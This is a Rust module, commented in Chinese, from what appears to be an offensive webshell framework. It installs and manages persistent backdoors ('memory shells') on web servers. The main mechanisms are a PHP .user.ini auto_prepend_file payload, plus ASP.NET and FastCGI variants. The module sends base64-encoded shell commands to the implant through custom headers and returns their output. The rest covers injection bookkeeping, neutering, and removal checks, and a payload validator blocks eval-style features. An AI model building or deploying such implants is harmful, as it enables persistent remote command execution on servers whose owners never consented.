//! 内存马（payload installer）后端。
//!
//! **准入约束（硬性）**：`install` 产出的句柄必须足以在**一个全新的 DoSword
//! 实例**上完成 `uninstall`（句柄里要能重建出 endpoint / token / 产物清单）。
//! 做不到的形态一律不实现 —— 否则等于给目标留后门。
//!
//! 当前仅实现 PHP：
//! - `php_user_ini`：写入 `.user.ini` 的 `auto_prepend_file` + 一个载荷文件，
//!   请求时自动加载。持久、可卸载（载荷自带自毁入口 + 句柄可还原原文件）。
//!
//! Java 内存马需要先给 JSP 协议补 `run_code` 通道（当前 stub 是固定分发），
//! 且存在 classloader 回收陷阱，另行排期。

pub mod aspx;
pub mod fcgi;
pub mod java;
mod java_payload;
pub mod php;

use dosword_sdk::domain::{MemoryShell, ProbeResult};

/// 操作头：ping / exec / uninstall。
pub const OP_HEADER: &str = "X-DSW-OP";
/// 令牌头：与载荷内嵌令牌做常量时间比较。
pub const TOKEN_HEADER: &str = "X-DSW-TOKEN";
/// 命令头：base64 后的命令（仅 exec）。
pub const CMD_HEADER: &str = "X-DSW-CMD";

pub use aspx::KIND_ASPNET_GLOBAL;
pub const KIND_PHP_USER_INI: &str = "php_user_ini";
pub const KIND_PHP_FCGI: &str = "php_fcgi";

// ---------------------------------------------------------------------------
// 内存马载荷的通用 HTTP 通道
//
// 载荷契约（PHP / Java / ASP.NET 一致）：
//   带 `X-DSW-OP` 与 `X-DSW-TOKEN` 请求头，响应体为 `DSW_MEM:...`：
//   ping → `DSW_MEM:<name>:OK`；exec → `DSW_MEM:<base64(输出)>`；
//   uninstall → `DSW_MEM:NEUTERED`。
// 因此传输层与形态无关，统一放在这里。
// ---------------------------------------------------------------------------

use base64::Engine as _;
use dosword_sdk::domain::AppSettings;

pub fn http_op(
    settings: &AppSettings,
    url: &str,
    token: &str,
    op: &str,
    cmd: Option<&str>,
) -> Result<String, String> {
    let mut headers = vec![
        (OP_HEADER.to_string(), op.to_string()),
        (TOKEN_HEADER.to_string(), token.to_string()),
    ];
    if let Some(cmd) = cmd {
        let encoded = base64::engine::general_purpose::STANDARD.encode(cmd.as_bytes());
        headers.push((CMD_HEADER.to_string(), encoded));
    }
    let response = crate::protocol::transport::send(
        settings,
        &crate::protocol::transport::TransportRequest {
            method: "POST".to_string(),
            url: url.to_string(),
            headers,
            body: Some(Vec::new()),
            timeout_secs: None,
        },
    )?;
    let body = String::from_utf8_lossy(&response.body).into_owned();
    if !(200..300).contains(&response.status) {
        return Err(format!(
            "HTTP {}：{}",
            response.status,
            body.chars().take(200).collect::<String>()
        ));
    }
    Ok(body)
}

pub fn check(settings: &AppSettings, url: &str, token: &str, name: &str) -> bool {
    http_op(settings, url, token, "ping", None)
        .map(|body| body.contains(&format!("DSW_MEM:{name}:OK")))
        .unwrap_or(false)
}

// ---------------------------------------------------------------------------
// P6 生命周期：幂等判定、多实例标识、只读核验与终态、Dry-Run 载荷契约
// ---------------------------------------------------------------------------

pub const STATUS_VERIFIED_REMOVED: &str = "VERIFIED_REMOVED";
pub const STATUS_INSTANCE_TERMINATED_UNVERIFIED: &str = "INSTANCE_TERMINATED_UNVERIFIED";
pub const STATUS_CLEANUP_FAILED_MANUAL_REQUIRED: &str = "CLEANUP_FAILED_MANUAL_REQUIRED";

pub fn is_terminal_lifecycle_status(status: &str) -> bool {
    matches!(
        status,
        STATUS_VERIFIED_REMOVED
            | STATUS_INSTANCE_TERMINATED_UNVERIFIED
            | STATUS_CLEANUP_FAILED_MANUAL_REQUIRED
    )
}

/// 卸载后只读核验的结果。
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum VerifyOutcome {
    /// 目标有响应（或 404/410），载荷不再响应 → 可确认已清除。
    Absent,
    /// 载荷仍然 pong → 清理失败，需要人工处理。
    StillActive,
    /// 无法完成核验（连接失败 / 非 404 的异常状态）。
    Unreachable(String),
}

impl VerifyOutcome {
    /// 对应的终态 token（供上层日志/UI 复用）。
    #[allow(dead_code)]
    pub fn label(&self) -> &'static str {
        match self {
            VerifyOutcome::Absent => STATUS_VERIFIED_REMOVED,
            VerifyOutcome::StillActive => STATUS_CLEANUP_FAILED_MANUAL_REQUIRED,
            VerifyOutcome::Unreachable(_) => STATUS_INSTANCE_TERMINATED_UNVERIFIED,
        }
    }
}

/// 只读核验：用 ping（无副作用）确认载荷是否还活着。
///
/// - `php_fcgi` 不落盘，无残留可验，直接 `Absent`；
/// - 目标正常响应且不带 `DSW_MEM:<name>:OK` → `Absent`；
/// - HTTP 404/410 → 文件已被删除，`Absent`；
/// - 载荷仍 pong → `StillActive`；
/// - 其余网络/HTTP 错误 → `Unreachable`（不静默标绿）。
pub fn verify_absent(settings: &AppSettings, handle: &MemoryShell) -> VerifyOutcome {
    if handle.kind == KIND_PHP_FCGI {
        return VerifyOutcome::Absent;
    }
    match http_op(settings, &handle.endpoint, &handle.token, "ping", None) {
        Ok(body) => {
            if body.contains(&format!("DSW_MEM:{}:OK", handle.name)) {
                VerifyOutcome::StillActive
            } else {
                VerifyOutcome::Absent
            }
        }
        Err(message) => {
            if message.starts_with("HTTP 404") || message.starts_with("HTTP 410") {
                VerifyOutcome::Absent
            } else {
                VerifyOutcome::Unreachable(message)
            }
        }
    }
}

/// 卸载指令本身失败时的终态判定：传输层连不上视为实例失联（未核验），
/// 其余（HTTP 4xx/5xx、响应异常）视为清理失败需人工处理。
pub fn classify_cleanup_failure(error: &str) -> &'static str {
    if error.contains("请求失败") || error.contains("timed out") || error.contains("超时") {
        STATUS_INSTANCE_TERMINATED_UNVERIFIED
    } else {
        STATUS_CLEANUP_FAILED_MANUAL_REQUIRED
    }
}

/// 从探测回包提取目标实例标识（Pod / 主机维度），缺省回落到 Shell id。
pub fn instance_id_from_probe(probe: &ProbeResult, fallback: &str) -> String {
    for key in [
        "POD_NAME",
        "K8S_POD_NAME",
        "HOSTNAME",
        "HOST_NAME",
        "SERVER_ADDR",
        "SERVER_NAME",
    ] {
        if let Some(value) = probe
            .info
            .get(key)
            .map(|item| item.trim())
            .filter(|item| !item.is_empty())
        {
            let clean: String = value
                .chars()
                .filter(|ch| !ch.is_control())
                .take(128)
                .collect();
            return clean;
        }
    }
    fallback.to_string()
}

/// 幂等判定：同形态 + 同目标坐标已有活跃/待生效句柄时返回它，避免重复注入叠加。
pub fn find_idempotent(
    existing: &[MemoryShell],
    kind: &str,
    dir: Option<&str>,
    fpm_target: Option<&str>,
    script: Option<&str>,
) -> Option<MemoryShell> {
    let is_live = |status: &str| matches!(status, "active" | "pending" | "stale");
    match kind {
        KIND_PHP_USER_INI => {
            let ini_path = format!("{}/.user.ini", dir?.trim().trim_end_matches('/'));
            existing
                .iter()
                .find(|handle| {
                    handle.kind == kind
                        && is_live(&handle.status)
                        && php_ini_path(handle).as_deref() == Some(ini_path.as_str())
                })
                .cloned()
        }
        KIND_ASPNET_GLOBAL => {
            let path = aspx::asax_path(dir?.trim());
            existing
                .iter()
                .find(|handle| {
                    handle.kind == kind && is_live(&handle.status) && handle.install_path == path
                })
                .cloned()
        }
        KIND_PHP_FCGI => {
            let target = fcgi::FcgiTarget::parse(fpm_target?.trim()).ok()?;
            let endpoint = target.to_string_value();
            let script = script?.trim();
            existing
                .iter()
                .find(|handle| {
                    handle.kind == kind
                        && is_live(&handle.status)
                        && handle.endpoint == endpoint
                        && handle.install_path == script
                })
                .cloned()
        }
        _ => None,
    }
}

fn php_ini_path(handle: &MemoryShell) -> Option<String> {
    serde_json::from_str::<php::PhpArtifact>(&handle.artifact)
        .ok()
        .map(|artifact| artifact.ini_path)
}

/// Dry-Run 门禁（本地、不触网）：校验载荷是否满足分发器契约且不含动态执行特征。
pub fn validate_payload_contract(kind: &str, payload: &str) -> Result<(), String> {
    if payload.len() < 64 {
        return Err(format!(
            "Dry-Run 拒绝（{kind}）：载荷异常过短（{} 字节）",
            payload.len()
        ));
    }
    if !payload.contains("DSW_MEM:") {
        return Err(format!("Dry-Run 拒绝（{kind}）：载荷缺少 DSW_MEM 响应契约"));
    }
    let lower = payload.to_ascii_lowercase();
    for forbidden in [
        "eval(",
        "eval (",
        "compileassemblyfromsource",
        "csharpcodeprovider",
    ] {
        if lower.contains(forbidden) {
            return Err(format!(
                "Dry-Run 拒绝（{kind}）：载荷出现禁用动态执行特征 {forbidden}"
            ));
        }
    }
    Ok(())
}

pub fn exec(
    settings: &AppSettings,
    url: &str,
    token: &str,
    command: &str,
) -> Result<String, String> {
    let body = http_op(settings, url, token, "exec", Some(command))?;
    body.strip_prefix("DSW_MEM:")
        .and_then(|rest| {
            base64::engine::general_purpose::STANDARD
                .decode(rest.trim())
                .ok()
        })
        .map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
        .ok_or_else(|| {
            format!(
                "响应格式异常：{}",
                body.chars().take(200).collect::<String>()
            )
        })
}

/// 中和载荷：改写为无害占位 + 从 `.user.ini` 摘除本载荷的 prepend 行。
///
/// **不会删除载荷文件** —— 目标 PHP 会缓存 `.user.ini` 内容 `user_ini.cache_ttl` 秒，
/// 直接删文件会让站点在该窗口内每个请求 500（已实测）。删除应在 TTL 之后进行。
pub fn uninstall_via_payload(settings: &AppSettings, url: &str, token: &str) -> Result<(), String> {
    let body = http_op(settings, url, token, "uninstall", None)?;
    if body.contains("DSW_MEM:NEUTERED") {
        Ok(())
    } else {
        Err(format!(
            "中和响应异常：{}",
            body.chars().take(200).collect::<String>()
        ))
    }
}

/// 判定 `php_user_ini` 在当前目标上是否可行。纯本地计算，不发网络请求。
///
/// `.user.ini` 由 CGI/FastCGI SAPI 解析；`php -S`（cli-server）**不支持**
/// （已实测），因此必须排除。`user_ini.filename` 为空表示该特性被禁用。
pub fn php_user_ini_preconditions(info: &ProbeResult) -> Result<(), String> {
    let sapi = info
        .info
        .get("PHP_SAPI")
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_default();
    if sapi.is_empty() {
        return Err("目标未上报 PHP_SAPI".to_string());
    }
    if !sapi.contains("fpm") && !sapi.contains("cgi") {
        return Err(format!(
            "当前 SAPI 为 {sapi}，.user.ini 仅在 CGI/FastCGI 下生效（php -S 不支持）"
        ));
    }
    let ini_name = info
        .info
        .get("user_ini_filename")
        .map(|s| s.trim().to_string())
        .unwrap_or_default();
    if ini_name.is_empty() {
        return Err("目标禁用了 user_ini（user_ini.filename 为空）".to_string());
    }
    if document_root(info).is_none() {
        return Err("目标未上报 DOCUMENT_ROOT".to_string());
    }
    Ok(())
}

/// 目标的 web 根目录（`DOCUMENT_ROOT` / `FileRoot`）。
pub fn document_root(info: &ProbeResult) -> Option<String> {
    info.info
        .get("DOCUMENT_ROOT")
        .or_else(|| info.info.get("FileRoot"))
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
}

/// 目标是否已经存在无法卸载的残留（调用方据此拒绝再次注入）。
pub fn has_orphan(shells: &[dosome_dto::MemoryShell]) -> bool {
    shells.iter().any(|item| item.status == "orphaned")
}

/// 让 storage 层与命令层共用同一类型。
pub mod dosome_dto {
    pub use dosword_sdk::domain::MemoryShell;
}

#[cfg(test)]
mod tests {
    use super::*;

    fn probe_with(sapi: &str, ini: &str, root: &str) -> ProbeResult {
        let mut info = std::collections::HashMap::new();
        if !sapi.is_empty() {
            info.insert("PHP_SAPI".to_string(), sapi.to_string());
        }
        if !ini.is_empty() {
            info.insert("user_ini_filename".to_string(), ini.to_string());
        }
        if !root.is_empty() {
            info.insert("DOCUMENT_ROOT".to_string(), root.to_string());
        }
        ProbeResult {
            status: String::new(),
            server: String::new(),
            web_server: String::new(),
            runtime: "php".to_string(),
            current_dir: String::new(),
            separator: "/".to_string(),
            message: String::new(),
            php_sapi: sapi.to_string(),
            arch: String::new(),
            extensions: Vec::new(),
            disable_functions: String::new(),
            info,
            capabilities: None,
        }
    }

    #[test]
    fn user_ini_requires_fpm_or_cgi() {
        // php -S 的 cli-server 不支持 .user.ini —— 实测确认，必须拒绝
        let err = php_user_ini_preconditions(&probe_with("cli-server", ".user.ini", "/var/www"))
            .unwrap_err();
        assert!(err.contains("CGI/FastCGI"), "{err}");
    }

    #[test]
    fn user_ini_accepts_fpm_and_cgi() {
        assert!(
            php_user_ini_preconditions(&probe_with("fpm-fcgi", ".user.ini", "/var/www")).is_ok()
        );
        assert!(php_user_ini_preconditions(&probe_with("cgi-fcgi", ".user.ini", "/srv")).is_ok());
    }

    #[test]
    fn user_ini_rejects_disabled_feature_and_missing_root() {
        let err = php_user_ini_preconditions(&probe_with("fpm-fcgi", "", "/var/www")).unwrap_err();
        assert!(err.contains("user_ini"), "{err}");
        let err = php_user_ini_preconditions(&probe_with("fpm-fcgi", ".user.ini", "")).unwrap_err();
        assert!(err.contains("DOCUMENT_ROOT"), "{err}");
    }

    fn sample_handle(kind: &str, status: &str) -> MemoryShell {
        MemoryShell {
            id: "h1".into(),
            workspace_id: "w".into(),
            shell_id: Some("s".into()),
            runtime: "php".into(),
            kind: kind.into(),
            name: "m1".into(),
            token: "t".into(),
            endpoint: "http://target/x.php".into(),
            install_path: "/var/www/.dsw_m1.php".into(),
            artifact: serde_json::json!({
                "payloadPath": "/var/www/.dsw_m1.php",
                "iniPath": "/var/www/.user.ini",
                "previousIni": null,
                "createdIni": true
            })
            .to_string(),
            status: status.into(),
            installed_at: "2026-01-01T00:00:00Z".into(),
            last_check_at: None,
            last_check_ok: false,
            uninstall_attempts: 0,
            notes: String::new(),
        }
    }

    #[test]
    fn idempotent_lookup_matches_same_kind_and_target_only() {
        let existing = vec![sample_handle(KIND_PHP_USER_INI, "active")];
        assert!(
            find_idempotent(&existing, KIND_PHP_USER_INI, Some("/var/www"), None, None).is_some(),
            "同目录已有活跃句柄应幂等返回"
        );
        assert!(
            find_idempotent(&existing, KIND_PHP_USER_INI, Some("/var/other"), None, None).is_none()
        );
        assert!(
            find_idempotent(&existing, KIND_ASPNET_GLOBAL, Some("/var/www"), None, None).is_none()
        );
        let removed = vec![sample_handle(KIND_PHP_USER_INI, STATUS_VERIFIED_REMOVED)];
        assert!(
            find_idempotent(&removed, KIND_PHP_USER_INI, Some("/var/www"), None, None).is_none(),
            "已移除句柄不应阻止重新注入"
        );
    }

    #[test]
    fn cleanup_error_classification_marks_unverified_vs_manual() {
        assert_eq!(
            classify_cleanup_failure("请求失败：连接被拒绝"),
            STATUS_INSTANCE_TERMINATED_UNVERIFIED
        );
        assert_eq!(
            classify_cleanup_failure("HTTP 403：forbidden"),
            STATUS_CLEANUP_FAILED_MANUAL_REQUIRED
        );
        assert_eq!(
            VerifyOutcome::Unreachable("x".into()).label(),
            STATUS_INSTANCE_TERMINATED_UNVERIFIED
        );
        assert_eq!(VerifyOutcome::Absent.label(), STATUS_VERIFIED_REMOVED);
        assert_eq!(
            VerifyOutcome::StillActive.label(),
            STATUS_CLEANUP_FAILED_MANUAL_REQUIRED
        );
    }

    #[test]
    fn instance_id_prefers_pod_then_host_then_fallback() {
        let mut probe = probe_with("fpm-fcgi", ".user.ini", "/var/www");
        probe.info.insert("HOSTNAME".into(), "web-7d9b-x4m2".into());
        assert_eq!(instance_id_from_probe(&probe, "shell-1"), "web-7d9b-x4m2");
        probe.info.insert("POD_NAME".into(), "order-pod-a".into());
        assert_eq!(instance_id_from_probe(&probe, "shell-1"), "order-pod-a");
        probe.info.clear();
        assert_eq!(instance_id_from_probe(&probe, "shell-1"), "shell-1");
    }

    #[test]
    fn dry_run_rejects_unsafe_or_short_payloads() {
        let good = php::build_payload("tok", "m1");
        assert!(validate_payload_contract(KIND_PHP_USER_INI, &good).is_ok());
        let aspx_good = aspx::build_payload("tok", "m1");
        assert!(validate_payload_contract(KIND_ASPNET_GLOBAL, &aspx_good).is_ok());
        assert!(validate_payload_contract("php_user_ini", "short").is_err());
        assert!(validate_payload_contract("php_user_ini", &format!("{good} eval(1);")).is_err());
        assert!(
            validate_payload_contract("sp", &"x".repeat(100)).is_err(),
            "缺少 DSW_MEM 契约应被拒绝"
        );
    }
}
